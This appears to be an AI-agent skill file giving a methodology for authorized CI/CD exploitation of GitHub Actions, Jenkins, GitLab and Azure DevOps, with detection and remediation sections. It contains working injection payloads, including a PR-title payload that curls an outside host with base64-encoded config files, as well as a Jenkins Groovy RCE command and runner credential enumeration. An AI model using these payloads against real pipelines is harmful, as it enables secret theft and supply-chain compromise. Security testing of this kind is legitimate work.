---
name: godmode-cicd-pipeline
description: "CI/CD pipeline exploitation for authorized assessments of GitHub Actions, GitLab CI, Jenkins, and Azure DevOps: poisoned pipeline execution (PPE), GitHub Actions script injection via untrusted ${{ github.* }} input, pwn requests (pull_request_target / workflow_run checking out and running fork code with secrets), self-hosted runner abuse and persistence, artifact/cache poisoning as a code-exec primitive, Jenkins Script Console / Groovy RCE and unauthenticated access, and GitLab CI .gitlab-ci.yml abuse. Load when reviewing or testing CI workflows, a repo's .github/workflows, a Jenkins/GitLab/Azure pipeline, or self-hosted runners."
version: "1.0.0"
last_verified: "2026-12-25"
category: cicd
surface: "CI/CD pipelines (GitHub Actions, GitLab CI, Jenkins, Azure DevOps)"
severity: critical
difficulty: advanced
triggers:
  - "ci/cd pentest"
  - "github actions injection"
  - "pull_request_target"
  - "poisoned pipeline execution"
  - "ppe"
  - "pwn request"
  - "self-hosted runner abuse"
  - "jenkins script console rce"
  - "gitlab ci exploit"
  - "workflow injection"
tags:
  - cicd
  - github-actions
  - jenkins
  - supply-chain
  - pipeline
mitre:
  - T1195.002
  - T1053
  - T1078
  - T1610
cwe:
  - CWE-94
  - CWE-78
  - CWE-829
owasp:
  - "A08:2021"
  - "CICD-SEC-1"
  - "CICD-SEC-4"
capec:
  - CAPEC-242
tools:
  - gato
  - poutine
  - gh
  - nuclei
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cicd-secrets
  - godmode-supply-chain
  - godmode-rce
authorization: required
sources:
  - title: "GitHub Security Lab — Keeping your GitHub Actions and workflows secure: Preventing pwn requests"
    url: "https://securitylab.github.com/research/github-actions-preventing-pwn-requests/"
    kind: research
  - title: "GitHub Security Lab — GitHub Actions: new patterns and mitigations (artifact/cache poisoning)"
    url: "https://securitylab.github.com/resources/github-actions-new-patterns-and-mitigations/"
    kind: research
  - title: "GitHub Docs — Securely using pull_request_target"
    url: "https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target"
    kind: docs
  - title: "OWASP Top 10 CI/CD Security Risks"
    url: "https://owasp.org/www-project-top-10-ci-cd-security-risks/"
    kind: standard
  - title: "Adnan Khan — The Monsters in Your Build Cache: GitHub Actions Cache Poisoning"
    url: "https://adnanthekhan.com/2024/05/06/the-monsters-in-your-build-cache-github-actions-cache-poisoning/"
    date: "2024-05"
    kind: research
  - title: "JFrog Security Research — pull_request_target Exploitation (Part 1)"
    url: "https://research.jfrog.com/post/part-1-pull-request-target-exploitation/"
    kind: research
  - title: "GitHub Security Lab — GHSL-2024-168 (Stencil, PPE)"
    url: "https://securitylab.github.com/advisories/GHSL-2024-168_Stencil/"
    date: "2024"
    kind: advisory
  - title: "Praetorian — Gato (GitHub Actions attack toolkit)"
    url: "https://github.com/praetorian-inc/gato"
    kind: tool
---

# CI/CD Pipeline Exploitation — Methodology

CI/CD is the softest high-value target in most orgs: pipelines run attacker-influenced code with production credentials, write to artifact registries, and hold cloud federation. The recurring root cause is **poisoned pipeline execution (PPE)** — getting your code to run inside a privileged pipeline context. From there it's secrets, cloud, and the software supply chain. This skill covers the four major platforms and the primitives that recur across all of them.

> **Authorization:** Pipeline attacks touch production credentials, package registries, and deploy targets. Only test repos/pipelines in a written scope, prefer a *canary* (benign callback, `env` exfil to a collaborator you control) over touching real deploy targets, and never publish artifacts or push to protected branches without explicit approval. Many bug-bounty programs scope CI separately. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the pipelines.** Enumerate workflow files, triggers, runner types, and where secrets/OIDC are used.
2. **Find attacker-controllable input** reaching a privileged run: fork PRs, issue/comment triggers, untrusted `${{ github.* }}` fields, downloaded artifacts.
3. **Pick the PPE class:** direct (you can edit the pipeline file in a branch that runs) or indirect (injection / pwn request from a fork).
4. **Get execution in the privileged context**, then enumerate the runner (env, tokens, OIDC) — hand off to `godmode-cicd-secrets`.
5. **Prove impact safely** (callback / print a redacted secret fingerprint), document trigger + file + line, remediate.

---

## Reconnaissance & Surface Mapping

```bash
# Enumerate workflows, triggers, runners, and third-party actions across an org/repo
gato enumerate -t <org>                       # self-hosted runners, secrets, injectable workflows
gato enumerate -r <org>/<repo>
poutine analyze_repo <org>/<repo>             # OpenSSF scanner for CI/CD misconfig & injection

# Manual map (GitHub)
ls .github/workflows/ && cat .github/workflows/*.yml
# triggers worth flagging:  pull_request_target, workflow_run, issue_comment, issues,
#                           schedule, workflow_dispatch; and `runs-on: self-hosted`
grep -rEn 'pull_request_target|workflow_run|issue_comment|self-hosted|\$\{\{ *github\.' .github/
```

**Trigger risk ranking (GitHub Actions):**

| Trigger | Runs fork code? | Has secrets/write token? | Risk |
|---|---|---|---|
| `pull_request` | yes (fork head) | **no** by default (read token, no secrets) | low (safe-by-design) |
| `pull_request_target` | if it checks out PR head | **yes** (base-repo secrets + write token) | **critical** |
| `workflow_run` | consumes prior-run artifacts | yes | **critical** (artifact poisoning) |
| `issue_comment` / `issues` | attacker text | yes | high (injection) |
| direct push to branch w/ workflow | yes | yes | critical (direct PPE) |

---

## Exploitation

### GitHub Actions — script injection via untrusted input

When a workflow interpolates attacker-controlled `${{ ... }}` context directly into a `run:` shell step, the value is substituted *before* the shell runs — so shell metacharacters execute. Injectable fields include PR/issue **title, body, branch name**, `head_ref`, commit message, and review body.

```yaml
# VULNERABLE step — attacker sets a PR title of:  a"; curl https://cb.oast.site?x=$(cat $HOME/.config/...|base64); echo "
- name: greet
  run: echo "Thanks for PR: ${{ github.event.pull_request.title }}"
#         ^ interpolated verbatim into the shell -> arbitrary command execution on the runner
```

```yaml
# Safe demonstration payload (authorized): prove execution with a benign callback, no secret theft
# PR branch name:  $(curl -s https://<your-collab>.oast.site/pwn)
```

Fix pattern (for the report): pass through `env:` and reference `"$VAR"`, never inline `${{ }}` into `run:`.

### GitHub Actions — pwn requests (pull_request_target / workflow_run)

`pull_request_target` runs in the **base** repo's privileged context (secrets + a read/write `GITHUB_TOKEN`) but is triggered by **fork** PRs. If such a workflow checks out and then builds/runs the PR head, fork code executes with full secrets — the classic "pwn request."

```yaml
# VULNERABLE: privileged context + checkout of untrusted PR head + run
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: ${{ github.event.pull_request.head.sha }} }   # fork code
      - run: npm ci && npm test        # <- runs attacker package.json scripts WITH secrets
```

A fork PR that adds a malicious `preinstall`/`postinstall` script, a `Makefile` target, a `pre-commit` hook, or a test that reads `env` then achieves RCE in the privileged runner. Real cases: GHSL-2024-168 (Stencil) and GHSA-cprm-c872-3fw7 (sdkman-cli) where PR code ran right after checkout. **workflow_run** variant: a low-priv `pull_request` run uploads a poisoned **artifact**, and a privileged `workflow_run` job downloads and executes it (see GitHub Security Lab "new patterns").

> Note: GitHub now ships a default event policy that **blocks `pull_request_target` from fork PRs in public repos** unless opted in (enforcement rolling out around Dec 2026). Confirm the target repo's policy and GHES version — older/self-hosted and opted-in repos remain exploitable.

### GitHub Actions — artifact & cache poisoning as code-exec

Caches are keyed largely by branch; an unprivileged workflow on a fork/feature branch can write a cache entry that a privileged workflow later restores and executes (poisoned toolchain/dependency). Adnan Khan (2024) demonstrated lateral movement from unprivileged → privileged workflows this way; a poisoned cache can even pass SLSA provenance because provenance signs the build, not the restored cache.

```bash
# Concept: unprivileged job restores/saves a cache key that a privileged job trusts.
# Poison the cached artifact (e.g. a built binary / node_modules) -> executed in the privileged run.
# GitHub later restricted post-job cache writes; verify the platform version still allows the path.
```

### Self-hosted runner abuse & persistence

Self-hosted runners (especially on public repos) are a prime target: by default they are **non-ephemeral**, so a single malicious job can persist on the host, steal other jobs' secrets, and pivot into the internal network.

```bash
# Detect self-hosted runners in workflows
grep -rn 'runs-on:.*self-hosted' .github/
# Once you have job execution on a self-hosted runner (via any PPE above):
id; hostname; env                      # often a non-ephemeral VM on the corp network
ls -la /home/*/actions-runner/         # runner install; .credentials, _work/ with other repos' data
# Enumerate the internal network / cloud metadata from the runner (hand to godmode-cicd-secrets)
```

Non-ephemeral runners let an attacker drop a background process that captures subsequent jobs. Recommend ephemeral (just-in-time) runners in the report.

### Jenkins — Script Console / Groovy RCE

Jenkins is a perennial RCE target. The **Script Console** (`/script`) runs arbitrary Groovy as the Jenkins user; `/scriptText` is the scriptable form. Unauthenticated/weakly-authed Jenkins, or a user with Overall/Administer (or Job/Configure for build-step injection), yields RCE.

```bash
# Unauthenticated check
curl -s http://<jenkins>/whoAmI/ ; curl -s http://<jenkins>/script   # 200 = console reachable

# Groovy RCE via scriptText (authorized)
curl -s -u user:token --data-urlencode \
  'script=println "id".execute().text' http://<jenkins>/scriptText
```

Other Jenkins paths: pipeline (`Jenkinsfile`) injection, build-parameter injection, credential dumping via Groovy (`com.cloudbees.plugins.credentials`), and the well-known CVE-2024-23897 (CLI arbitrary file read) — verify version against the advisory.

### GitLab CI & Azure DevOps

- **GitLab CI:** `.gitlab-ci.yml` runs on shared/specific runners with CI/CD variables; MR pipelines from forks and `rules`/`when` misconfig create PPE. Protected variables leak to unprotected branches if not scoped. Group/project runners can be abused like self-hosted runners.
- **Azure DevOps:** YAML pipelines, "Settable at queue time" variables, and the classic `pr` trigger on public projects allow fork-PR execution; service connections are the high-value secret.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-05 | **GitHub Actions cache poisoning** → privileged code exec / provenance bypass | repos sharing caches across trust levels | Adnan Khan; GitHub later limited post-job writes |
| 2024 | **GHSL-2024-168 (Stencil), GHSA-cprm-c872-3fw7 (sdkman-cli)** PPE via PR code run after checkout | workflows running untrusted PR head w/ secrets | GitHub Security Lab / JFrog |
| 2024-01 | **CVE-2024-23897** Jenkins CLI arbitrary file read (→ secret/credential disclosure, chainable to RCE) | Jenkins < 2.442 / LTS < 2.426.3 | verify version vs. advisory |
| 2026 | **Default block of `pull_request_target` from forks in public repos** (opt-in to keep) | GitHub.com public repos | shrinks the pwn-request surface; check repo policy |
| ongoing | **Non-ephemeral self-hosted runners** = persistence + cross-job secret theft | public repos with self-hosted runners | recommend JIT/ephemeral runners |
| ongoing | **Artifact poisoning via workflow_run** downloading untrusted prior-run artifacts | privileged consumer workflows | GitHub Security Lab "new patterns" |

Confirm every CVE's affected versions against the vendor advisory before asserting applicability.

## Proving Impact (Safe PoC)

- **Callback, not theft.** Prove execution with a benign out-of-band callback (`curl https://<collab>.oast.site/$(hostname)`), or print a **non-reversible fingerprint** of a secret (`echo $SECRET | sha256sum | cut -c1-8`) — never the secret itself.
- **No real deploys / publishes.** Do not push to protected branches, publish packages, or touch production deploy targets to "prove it."
- **Scope the canary.** For cache/artifact poisoning, drop a harmless marker file the privileged job will surface; show it ran, don't ship malware.
- Record the **exact trigger, workflow file, and line**, plus which secrets/OIDC the context exposes — that's the finding and the fix.

## Detection / Defender View

- **GitHub:** audit workflow runs on `pull_request_target`/`workflow_run`; alert on fork-PR edits to `.github/workflows`; monitor `GITHUB_TOKEN` write actions and OIDC token requests from PR-triggered runs; watch for unexpected outbound from runners.
- **Runner telemetry:** on self-hosted runners, EDR for new persistent processes, outbound to OAST domains, reads of `_work/` across repos, access to `169.254.169.254`.
- **Jenkins:** access logs for `/script`, `/scriptText`, `/cli`; new/modified jobs; Groovy executions; auth on the whole instance.
- **Cache/artifact:** anomaly on cache keys written by low-trust branches and restored by release jobs; artifact size/content changes between runs.
- **Hunt:** workflows that `checkout` a PR `head.sha` then `run` build/test with `secrets:`; interpolated `${{ github.event.* }}` in `run:` steps.

## Remediation

- **Never run untrusted code with secrets.** Keep fork-PR validation on `pull_request` (no secrets). If `pull_request_target` is required, **do not check out the PR head**; if you must, split into a safe unprivileged build + a privileged step that only consumes vetted outputs, behind a maintainer approval gate (`environment` protection).
- **Kill script injection.** Pass untrusted context via `env:` and quote `"$VAR"`; never inline `${{ github.event.* }}` into `run:`. Use `actions/github-script` with arguments, or `zizmor`/`poutine`/CodeQL Actions queries in CI.
- **Least-privilege tokens.** Set `permissions:` to the minimum (default to `contents: read`); restrict `id-token: write`.
- **Pin actions to commit SHAs**, not tags; allowlist actions org-wide.
- **Ephemeral self-hosted runners** (JIT), isolated from the corp network and from public-repo workflows; never use self-hosted runners on public repos without hardening.
- **Scope caches/artifacts** by trust level; don't let PR workflows write caches/artifacts that release workflows consume.
- **Jenkins:** require auth everywhere, disable/lock the Script Console, use folders + least-privilege, keep plugins patched.

## Engagement Cheatsheet

```bash
# 1. Enumerate
gato enumerate -t <org>; poutine analyze_repo <org>/<repo>; grep -rEn 'pull_request_target|workflow_run|self-hosted|\$\{\{ *github\.' .github/
# 2. Pick PPE: injection (${{ github.event.* }} in run:) or pwn request (checkout PR head + run + secrets)
# 3. Deliver via fork PR / crafted title / poisoned artifact; benign OAST callback
# 4. On the runner: id; env; look for OIDC + tokens (-> godmode-cicd-secrets)
# 5. Jenkins: curl .../scriptText  script=println "id".execute().text
# 6. Prove safely, document trigger+file+line, remediate
```

## Pitfalls & OPSEC

- `pull_request` (no suffix) does **not** expose secrets to fork code — don't report it as a secret-exfil bug; the danger is `pull_request_target`/`workflow_run`.
- GitHub's 2026 default policy may already block fork `pull_request_target` on public repos — verify before assuming exploitability; GHES and opted-in repos differ.
- Injection requires the field to hit a `run:`/eval sink unquoted — a value only used in `if:`/`env:` referenced as `"$VAR"` is usually safe.
- Cache-write-after-job was restricted by GitHub; confirm the platform version still permits the poisoning path.
- CI runs are **loud and logged** — your PR, callback domain, and runner commands are all recorded; coordinate noisy tests with the client.
- Don't exfiltrate real secrets to prove a point; a fingerprint or callback is sufficient and keeps you in scope.

## Key References

- CWE-94 (code injection), CWE-78 (OS command injection), CWE-829 (untrusted inclusion); OWASP A08:2021; OWASP CI/CD Top 10 (CICD-SEC-1 Insufficient Flow Control, CICD-SEC-4 Poisoned Pipeline Execution); CAPEC-242; ATT&CK T1195.002, T1053, T1078.
- GitHub Security Lab — Preventing pwn requests — https://securitylab.github.com/research/github-actions-preventing-pwn-requests/
- GitHub Security Lab — New patterns & mitigations — https://securitylab.github.com/resources/github-actions-new-patterns-and-mitigations/
- GitHub Docs — Securely using pull_request_target — https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target
- OWASP Top 10 CI/CD Security Risks — https://owasp.org/www-project-top-10-ci-cd-security-risks/
- Adnan Khan — GitHub Actions cache poisoning — https://adnanthekhan.com/2024/05/06/the-monsters-in-your-build-cache-github-actions-cache-poisoning/
- JFrog — pull_request_target exploitation — https://research.jfrog.com/post/part-1-pull-request-target-exploitation/
- Tools: Gato https://github.com/praetorian-inc/gato · poutine https://github.com/boostsecurityio/poutine
